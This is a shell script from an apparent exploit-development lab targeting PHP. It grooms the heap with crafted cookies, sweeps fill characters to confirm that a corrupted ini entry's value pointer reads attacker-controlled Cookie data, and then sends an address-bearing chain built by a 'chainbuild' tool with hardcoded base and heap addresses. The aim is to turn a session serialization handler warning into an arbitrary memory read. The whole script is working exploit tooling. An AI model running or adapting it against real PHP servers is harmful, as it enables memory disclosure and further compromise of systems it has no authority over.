#!/bin/sh
# Ask whether the corrupted ini entry reads its value text from the Cookie or from .htaccess.
#
# mkht2.py numbers entry values 8 x ('A'+i) + ruler, so session.serialize_handler (entry 2) reads
# "CCCCCCCC0123456789ABCDEF", which is also exactly what labfuzz writes into a Cookie value with the
# default -ckchar C. The handler warning therefore cannot yet tell the two sources apart. Sweeping
# -ckchar over letters no entry uses settles it: if the handler text follows the Cookie letter, the
# entry's value pointer was redirected into the Cookie's duplicated string, which means the word we
# write is the word PHP reads, and a chain word holding an address turns the warning into an
# arbitrary read of that address.
#
# usage: [BASE=8700] [SPEC=<spec.json>] sh tmp/lab/charwatch.sh
set -u
cd . || exit 1
LAB=tmp/lab
DOC=$PWD/$LAB/htdocs
OUT=$LAB/charwatch.out
: > "$OUT"
NEXT="${BASE:-8700}"

probe() {
    label="$1"; shift
    port=$NEXT
    NEXT=$((NEXT + 1))
    dir=$PWD/$LAB/cw/$label
    rm -rf "$dir"; mkdir -p "$dir"
    PORT=$port DOC=$DOC N=1 TAG="cw_$label" \
        ARGS="-timeout 40s -repeat 1 -path /leak.php -dump $dir $*" \
        sh $LAB/fast.sh >/dev/null 2>&1
    body=$(ls "$dir"/*.html 2>/dev/null | head -1)
    if [ -z "$body" ]; then
        echo "NORESP $label port=$port" | tee -a "$OUT"
        return
    fi
    handler=$(sed -n 's/.*serialization handler "\([^"]*\)".*/\1/p' "$body" | head -1)
    hdr=$(ls "$dir"/*.hdr 2>/dev/null | head -1)
    cookie=$(sed -n 's/^[Ss]et-[Cc]ookie: //p' "$hdr" 2>/dev/null | head -1 | tr -d '\r')
    size=$(wc -c < "$body" | tr -d ' ')
    echo "SHAPE $label size=$size handler=[$handler] cookie=[$cookie]" | tee -a "$OUT"
}

SPEC="${SPEC:-$LAB/plain-spec.json}"
python3 $LAB/mkht2.py "$SPEC" >/dev/null 2>&1

for ch in C Z Q K W; do
    probe "ch$ch" -chunked -mode mix -cmode progress -size 1048576 -ckgroom 26 -cklen 24 \
        -ckchar "$ch" -ckurl
done

# The same letters with the chain, whose first words are addresses.
CK=$(bin/chainbuild -stage leak -base 0x7ffff3a00000 -heap 0x555555800000 -text-off 32 -fd 3 \
    -out-hex "$LAB/cw-chain.txt" >/dev/null 2>&1; cat "$LAB/cw-chain.txt" | tr -d '\n\r ')
for ch in C Z; do
    probe "chain$ch" -chunked -mode mix -cmode progress -size 1048576 -cklen 24 -ckgroom 26 \
        -ckchar "$ch" -ckurl -ckseq "$CK"
done

echo "CHARWATCHDONE" | tee -a "$OUT"
